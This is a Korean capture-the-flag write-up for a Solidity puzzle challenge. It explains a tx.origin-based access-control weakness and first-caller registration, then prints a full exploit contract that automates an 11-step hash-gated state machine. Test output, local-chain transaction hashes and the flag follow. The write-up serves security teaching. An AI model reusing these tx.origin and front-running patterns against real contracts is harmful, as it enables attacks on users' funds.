# upside-4-afterimage-transit solutions

## 1) 챌린지 요약
- 챌린지명: `upside-4-afterimage-transit`
- 난이도: 리포지토리 문서상 명시 없음
- 한 줄 설명: `tx.origin` 기반 학습자 식별과 컨트랙트 호출 강제를 동시에 만족하면서, 해시 기반 상태 머신(11단계)을 정확히 완주해 `isSolved()`를 `true`로 만들어야 하는 퍼즐형 Web3 문제입니다.

`isSolved()` 전체 코드는 아래와 같습니다.

```solidity
function isSolved() external view returns (bool) {
    return challenger != address(0) && solvedByLearner[challenger];
}
```

설명(쉬운 한국어):
- 먼저 `register()`가 한 번이라도 호출되어 `challenger`가 채워져 있어야 합니다.
- 그 다음 `challenger` 주소를 키로 하는 `solvedByLearner[challenger]`가 `true`여야 최종 클리어입니다.
- 즉, “누가 클리어로 인정받을 사람인지(`challenger`)”와 “그 사람이 실제로 solve 검증을 통과했는지”를 동시에 만족해야 합니다.

계약 구조(파일명 | 역할):

| 파일명 | 역할 |
|---|---|
| `source/Challenge.sol` | 사용자 진입점, `register()`와 최종 `isSolved()` 제공 |
| `source/BaseChallenge.sol` | 등록/초기화/검증(`solve`) 생명주기 관리 |
| `source/AfterimageTransit.sol` | learner별 컴포넌트 저장, `_verify`에서 번들 앵커 검증 |
| `source/AfterimageFactory.sol` | 모듈 3종 배포 및 링크/오라클 바인딩 |
| `source/AfterimageReturndata.sol` | oversize/bounded returndata 경로 상태 머신 |
| `source/AfterimageTransient.sol` | transient storage 관찰 경로 상태 머신 |
| `source/AfterimageBundle.sol` | 두 경로 결과를 합산해 `routeAnchor` 계산 |
| `source/AfterimageRoute.sol` | `learnerRouteOnly` 접근 제어 (`tx.origin == learner` + 컨트랙트 호출 강제) |
| `source/AfterimageHarness.sol` | transient lock 관찰용 하니스 |
| `source/AfterimageOracle.sol` | bounded/oversize oracle 데이터 소스 |

## 2) 루트 원인 (Root Cause)
1. 비유(쉬운 설명)
- 박물관 입장 시스템을 생각하면 이해가 쉽습니다. “입장권 주인 이름”은 맨 처음 줄 선 사람이 한 번만 적을 수 있고, 실제 전시관 문은 “본인(EOA)이 뒤에 있고, 앞에서는 가이드(컨트랙트)가 문을 열어야만” 통과되게 되어 있습니다. 이 설계에서는 가이드가 체크리스트를 완벽히 따라 문을 하나씩 열면 최종 관문까지 도달할 수 있습니다.

2. 취약점 클래스
- `Access Control / Authentication 설계 취약점 (tx.origin 결합 + 최초 등록자 선점)`

3. 취약 코드 스니펫 (file:line)
- `source/Challenge.sol:9-11`

```solidity
function register() external {
    require(challenger == address(0));
    challenger = tx.origin;
```

- `source/AfterimageRoute.sol:22-25`

```solidity
function _learnerRouteOnly() internal view {
    if (!routeInitialized) revert Accessgrant();
    if (tx.origin != learner) revert LearnerOriginOnly(learner, tx.origin);
    if (msg.sender == tx.origin || msg.sender.code.length == 0) revert Accessgrant();
}
```

4. 라인별 문제 설명
- `require(challenger == address(0));`
  - challenger 슬롯이 1회성이라 먼저 호출한 계정이 영구 선점합니다.
- `challenger = tx.origin;`
  - 명시적 권한자/allowlist 없이 단순 최초 호출자를 신뢰합니다.
- `if (tx.origin != learner)`
  - 인증 기준이 `msg.sender`가 아니라 `tx.origin` 중심이라, “EOA + 오케스트레이터 컨트랙트” 조합이 핵심 경로가 됩니다.
- `if (msg.sender == tx.origin || msg.sender.code.length == 0)`
  - 반드시 컨트랙트 호출이어야 하므로, 공격자는 오케스트레이터 컨트랙트로 전체 단계를 자동화하게 됩니다.

## 3) 위협 모델 / 위협 시나리오
6축 분류:

| 축 | 한국어 설명 | 코드 근거 |
|---|---|---|
| Actor | `learner` EOA(`tx.origin`)와 오케스트레이터 컨트랙트(`msg.sender`)의 2중 주체 | `source/AfterimageRoute.sol:24-25` |
| Entity | `Challenge`(등록/클리어 판정), `Returndata/Transient`(상태 머신), `Bundle`(최종 앵커) | `source/Challenge.sol:9-19`, `source/AfterimageBundle.sol:21-39` |
| Asset | `challenger`, `solvedByLearner[challenger]`, `routeAnchor` | `source/Challenge.sol:7-19`, `source/AfterimageTransit.sol:41-46` |
| Flow | `register -> init -> 11단계 모듈 호출 -> solve -> isSolved` | `notes/static-findings.md` S-01 경로 |
| Status | 등록/초기화 여부, `usher` 고정, `successMask` 누적, `lacquerMark/nightMark` 완성 | `source/BaseChallenge.sol:28-44`, `source/AfterimageTransient.sol:76,102,130,151` |
| Control | `learnerRouteOnly`, 단계별 `keccak256` ticket/receipt 검증, oracle bound-lab 제약 | `source/AfterimageRoute.sol:22-26`, `source/AfterimageReturndata.sol:70-192` |

위협 시나리오 문장(템플릿 적용):

```text
[tx.origin 기반 인증 + 컨트랙트 호출 강제] 때문에,
[오케스트레이터 컨트랙트를 제어하는 learner]가 [liftVeil/tieRibbon]를 통해
[Returndata/Transient 상태머신]에 작용하여
[solvedByLearner[challenger] 및 최종 isSolved 결과]에 영향을 줄 수 있다.
```

매칭 Core Pattern:
- `Pattern 01: Actor -> Entity -> Asset`

공격(해결) 흐름:

```text
Step 1: player가 register() 호출
  -> Result: challenger=player, learner 등록/초기화 완료

Step 2: Solve 컨트랙트 배포 후 exploit() 호출
  -> Result: msg.sender=Solve, tx.origin=player 조합 확보

Step 3: _phase1 (tieRibbon -> liftVeil -> pressGlass -> tasteWake)
  -> Result: 초기 라우트/veil/oversize 검증 상태 충족

Step 4: _phase2 (echoGlass -> pinLantern -> windSpool -> sipSpool -> lacquerSpool -> snuffLantern -> nameNight)
  -> Result: ribbonKnot/lacquerMark/nightMark 등 종단 상태 완성

Step 5: challenge.solve() 호출
  -> Result: _verify 통과, solvedByLearner[player]=true

Step 6: Challenge.isSolved() 조회
  -> Result: isSolved() = true
```

## 4) 해결 방법 (Exploit)
전략 선택 근거(FP/TP triage 기반):
- `notes/fp-tp-triage.md` 기준으로 S-03/S-04/S-05/S-06은 FP, S-07은 Inconclusive였습니다.
- S-02(최초 challenger 선점)는 TP지만 단독으로는 `isSolved()`를 만들 수 없습니다.
- 그래서 실전 전략은 “S-02 리스크를 피하기 위해 먼저 `register()`를 선점”하고, 이후 퍼즐의 정식 상태머신(S-01)을 오케스트레이터 컨트랙트로 정확히 자동 수행하는 방식으로 선택했습니다.

공격 전제조건 체크리스트:
- [x] `register()`를 먼저 호출해 `challenger`를 내 EOA로 고정
- [x] learner별 `returndataByLearner`, `transientByLearner` 주소 확보
- [x] `tx.origin == learner`를 유지한 채 컨트랙트(`Solve`)가 모듈 함수를 호출할 수 있는 실행 환경
- [x] 단계별 `memo/ticket/receipt` 해시를 정확히 계산
- [x] 마지막에 `challenge.solve()`까지 호출

익스플로잇 계약 코드(전체 `Solve` 컨트랙트, 한국어 인라인 주석):

```solidity
contract Solve {
    address public immutable challengeAddr; // 최종 solve()를 호출할 대상 챌린지
    IReturndata public immutable rd; // Returndata 모듈 주소 인터페이스
    ITransient public immutable tr; // Transient 모듈 주소 인터페이스

    constructor(address _challenge, address _rd, address _tr) {
        challengeAddr = _challenge;
        rd = IReturndata(_rd);
        tr = ITransient(_tr);
    }

    function exploit() external {
        _phase1(); // 초반 4단계 상태 전이
        _phase2(); // 후반 7단계 상태 전이
        IChallenge(challengeAddr).solve(); // 최종 검증 비트 반영
    }

    /// Steps 1-4: tie ribbon, lift veil, press glass, taste wake
    function _phase1() internal {
        address solver = address(this); // 모듈이 기대하는 operator(msg.sender)로 현재 컨트랙트를 사용
        bytes32 seed = rd.seed(); // 초기화 시 결정된 seed를 읽어 해시 파라미터 일치
        address learner = rd.learner(); // tx.origin과 일치해야 하는 learner 기준 주소

        // Step 1: tr.tieRibbon
        // Transient 경로의 route/binder/ticket을 계약이 요구하는 공식대로 계산
        bytes32 ribbonRoute_tr = keccak256(abi.encodePacked(seed, learner, solver, "TRANSIENT_ROUTE"));
        bytes32 binder = keccak256(abi.encodePacked(ribbonRoute_tr, seed, solver, "TRANSIENT_BIND"));
        bytes32 ticket1 = keccak256(abi.encodePacked(seed, learner, solver, ribbonRoute_tr, binder, uint256(1), "TRANSIENT_BIND"));
        tr.tieRibbon(binder, ticket1);

        // Step 2: rd.liftVeil
        // Returndata 경로의 시작 memo/ticket 생성
        bytes32 ribbonRoute_rd = keccak256(abi.encodePacked(seed, learner, solver, "AFTER_ROUTE"));
        bytes32 memo2 = keccak256(abi.encodePacked(ribbonRoute_rd, seed, solver, "AFTER_SURVEY_OPEN"));
        bytes32 ticket2 = keccak256(abi.encodePacked(seed, learner, solver, ribbonRoute_rd, memo2, uint256(1), "AFTER_SURVEY_OPEN"));
        rd.liftVeil(memo2, ticket2);

        // Step 3: tr.pressGlass
        // 앞 단계 결과(tr.ribbonKnot, rd.veilGlyph)를 receipt에 묶어서 전달
        bytes32 receipt3 = keccak256(abi.encodePacked(tr.ribbonKnot(), rd.veilGlyph(), solver, address(tr), "HOLD_DRAFT"));
        tr.pressGlass(receipt3);

        // Step 4: rd.tasteWake
        // oversizeWords는 컨트랙트 상수/상태에 맞춰 읽어와야 cap-revert 증명 단계 통과
        uint256 oversizeWords = rd.oversizeWords();
        bytes32 receipt4 = keccak256(abi.encodePacked(rd.veilGlyph(), oversizeWords, solver, address(rd), "AFTER_OVERSIZE"));
        rd.tasteWake(oversizeWords, receipt4);
    }

    /// Steps 5-11: echo glass, pin lantern, wind spool, sip spool, lacquer spool, snuff lantern, name night
    function _phase2() internal {
        address solver = address(this); // 모든 단계에서 동일 operator를 유지해야 usher 검증 통과
        bytes32 seed = rd.seed();
        address learner = rd.learner();
        bytes32 ribbonRoute_tr = tr.ribbonRoute();

        // Step 5: tr.echoGlass
        {
            bytes32 ribbonKnot = tr.ribbonKnot();
            bytes32 surveyCommit = rd.surveyCommit();
            uint8 successMask = tr.successMask();
            uint256 nonce_tr = tr.nonce();
            bytes32 memo5 = keccak256(abi.encodePacked(ribbonKnot, surveyCommit, successMask, "ROLLBACK_PROOF"));
            bytes32 ticket5 = keccak256(abi.encodePacked(seed, learner, solver, ribbonRoute_tr, memo5, ribbonKnot, successMask, nonce_tr + 1, "ROLLBACK_PROOF"));
            tr.echoGlass(memo5, ticket5);
        }

        // Step 6: tr.pinLantern
        {
            bytes32 ribbonKnot = tr.ribbonKnot();
            uint8 successMask = tr.successMask();
            uint256 nonce_tr = tr.nonce();
            bytes32 wakeFingerprint = rd.wakeFingerprint();
            bytes32 memo6 = keccak256(abi.encodePacked(ribbonKnot, wakeFingerprint, successMask, "ARM_CLEANUP"));
            bytes32 ticket6 = keccak256(abi.encodePacked(seed, learner, solver, ribbonRoute_tr, memo6, ribbonKnot, successMask, nonce_tr + 1, "ARM_CLEANUP"));
            tr.pinLantern(memo6, ticket6);
        }

        // Step 7: rd.windSpool
        {
            bytes32 surveyCommit = rd.surveyCommit();
            bytes32 observedFp = rd.observedOversizeFingerprint();
            uint256 cap = rd.cap();
            // 캡처 윈도우 계산 공식을 계약과 동일하게 구현해 expected 값 일치
            uint256 captureWindow = (uint256(keccak256(abi.encodePacked("AFTER_OVERSIZE_FP", rd.oversizeWords(), seed))) % 7) + 2;
            bytes32 ribbonKnot = tr.ribbonKnot();
            uint8 successMask = tr.successMask();
            bytes32 memo7 = keccak256(abi.encodePacked(surveyCommit, observedFp, ribbonKnot, cap, captureWindow, "AFTER_ARM"));
            bytes32 ticket7 = keccak256(abi.encodePacked(seed, learner, solver, surveyCommit, captureWindow, memo7, successMask, rd.boundedCaptureCount() + 1, "AFTER_ARM"));
            rd.windSpool(captureWindow, memo7, ticket7);
        }

        // Step 8: rd.sipSpool
        {
            uint256 captureWindow = rd.stagedCaptureWords();
            bytes32 spoolGlyph = rd.spoolGlyph();
            bytes32 receipt8 = keccak256(abi.encodePacked(spoolGlyph, captureWindow, solver, address(rd), "AFTER_EXEC"));
            rd.sipSpool(receipt8);
        }

        // Step 9: rd.lacquerSpool
        {
            bytes32 spoolGlyph = rd.spoolGlyph();
            bytes32 stagedCopyHash = rd.stagedCopyHash();
            uint256 stagedCopySize = rd.stagedCopySize();
            bytes32 lanternMark = tr.lanternMark();
            bytes32 receipt9 = keccak256(abi.encodePacked(spoolGlyph, stagedCopyHash, stagedCopySize, lanternMark, solver, address(rd), "AFTER_SEAL"));
            rd.lacquerSpool(receipt9);
        }

        // Step 10: tr.snuffLantern
        {
            bytes32 ribbonKnot = tr.ribbonKnot();
            bytes32 spoolGlyph = rd.spoolGlyph();
            uint8 successMask = tr.successMask();
            bytes32 receipt10 = keccak256(abi.encodePacked(ribbonKnot, spoolGlyph, successMask, solver, address(tr), "EXECUTE_CLEANUP"));
            tr.snuffLantern(receipt10);
        }

        // Step 11: tr.nameNight
        {
            bytes32 ribbonKnot = tr.ribbonKnot();
            bytes32 lacquerMark = rd.lacquerMark();
            uint256 nonce_tr = tr.nonce();
            bytes32 receipt11 = keccak256(abi.encodePacked(ribbonKnot, lacquerMark, ribbonRoute_tr, nonce_tr + 1, "SEAL_LIFECYCLE"));
            tr.nameNight(receipt11);
        }
    }
}
```

`forge test` 결과:

```text
No files changed, compilation skipped

Ran 1 test for test/Solve.t.sol:SolveTest
[PASS] testExploit() (gas: 11264381)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 3.17ms (1.88ms CPU time)

Ran 1 test suite in 9.06ms (3.17ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

온체인 트랜잭션 해시 및 브로드캐스트 요약:
- 요청된 `evidence/tx/.txt`는 현재 저장소에 파일이 었습니다.
- 대신 실제 브로드캐스트 산출물 `poc/broadcast/Solve.s.sol/31337/run-latest.json`에서 확인한 결과는 다음과 같습니다.
  - `register()` 호출 tx: `0x1020bd26eb16d7fecb1cab00b599c6d4d4ad861f76292f058efebf43e5307a30` (`status=0x1`)
  - `Solve` 배포 tx: `0xfe07a5ee2b37de8e7bd6ce7b72c08d7a6031f4ff8a355287030d933bb6cd2f29` (`status=0x1`)
  - `exploit()` 실행 tx: `0xc6a9f020538da476c8bcc269f096c38f059d16387f1f2ba04a326a40c052d244` (`status=0x1`)

## 5) 플래그
```text
UPSIDE{cf41ff3e8be46cc924ab82aeb44ad2d8acd4ff90c11aadc3d5575b8bb3a47a7e}
```

## 6) 사고 과정 (Thought Process)
처음에는 `source/Challenge.sol`을 가장 먼저 읽었습니다. 이유는 CTF에서 항상 최종 조건(`isSolved()`)을 먼저 알아야 분석 범위를 줄일 수 있기 때문입니다. 여기서 `challenger`와 `solvedByLearner[challenger]`의 결합 조건을 보고, “등록 주체 선점”과 “실제 solve 경로”를 분리해서 봐야 한다고 판단했습니다.

첫 의심은 `register()`의 1회성 `challenger = tx.origin`에 생겼습니다. 이건 FP/TP triage에서도 S-02로 TP가 나왔고, 실제로 먼저 호출한 사람이 해결 크레딧을 가져갈 수 있는 설계였습니다. 다만 이건 단독으로는 클리어를 만들지 못해서, 바로 exploit로 이어지지는 않았습니다.

다음으로 버린 가설(FP)은 세 가지였습니다. (1) `AfterimageFactory.deploy` 무제한 호출(S-03): 외부 배포 번들이 `AfterimageTransit.bundleByLearner`에 연결되지 않아 막혔습니다. (2) `initialize/link` 선점(S-04): 배포 트랜잭션 원자성 때문에 개입 창이 없었습니다. (3) `usher` 탈취(S-05): `tx.origin == learner` + 단일 operator 고정 때문에 교차 사용자 탈취가 성립하지 않았습니다.

TP를 최종적으로 확신하게 만든 근거는 동적 검증이었습니다. `Solve.t.sol`에서 `vm.startPrank(player, player)`로 `tx.origin/player`를 고정한 상태로 `Solve` 컨트랙트를 통해 11단계를 순서대로 실행하면 `challenge.isSolved()`가 `true`가 되는 것을 확인했습니다. 즉 핵심은 “권한 우회”보다 “엄격한 상태머신을 정확히 맞추는 실행 자동화”였습니다.

개발 중 장애물은 해시 재현이었습니다. 특히 `nonce + 1`, `successMask`, `surveyCommit`, `spoolGlyph`, `lacquerMark`처럼 이전 단계 산출값이 다음 검증값에 연쇄 반영되는 구간에서 한 값이라도 틀리면 즉시 revert가 발생했습니다. 이 문제는 각 단계 직전에 on-chain state를 다시 조회해 receipt/ticket을 계산하는 방식으로 해결했습니다.

## 7) AI 기여

| Phase (1-4) | 사용 스킬 | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Model / Scenario Analysis | 엔트리포인트 기준으로 6축(Actor/Entity/Asset/Flow/Status/Control) 분해, S-01~S-07 시나리오를 코드 근거와 함께 정리 | 어떤 시나리오를 우선 검증할지 우선순위 결정 |
| 2 | Static Analysis | `source` 전체 호출 그래프를 따라 `isSolved()`까지 도달 경로와 dead-end(FP 후보) 근거를 정적 추적 | 정적 결과를 실제 검증 대상으로 채택할지 선택 |
| 2 | Dynamic Analysis | `poc/test/Solve.t.sol` 기반으로 exploit 경로를 테스트하고 PASS 로그 확보 | 테스트 환경/계정(prank 방식)과 실행 타이밍 확정 |
| 3 | FP / TP Evaluation | S-02를 TP, S-03/04/05/06을 FP, S-01/07을 Inconclusive로 분류하고 이유를 문서화 | triage 결과 중 실제 공격 전략에 반영할 항목 선택 |
| 4 | Exploit / PoC Development | `Solve.sol`에서 11단계 hash/receipt 계산 자동화, `Solve.s.sol` 브로드캐스트 흐름 구성, 트랜잭션/플래그 증거 연결 | 실제 브로드캐스트 실행과 플래그 제출 결정 |
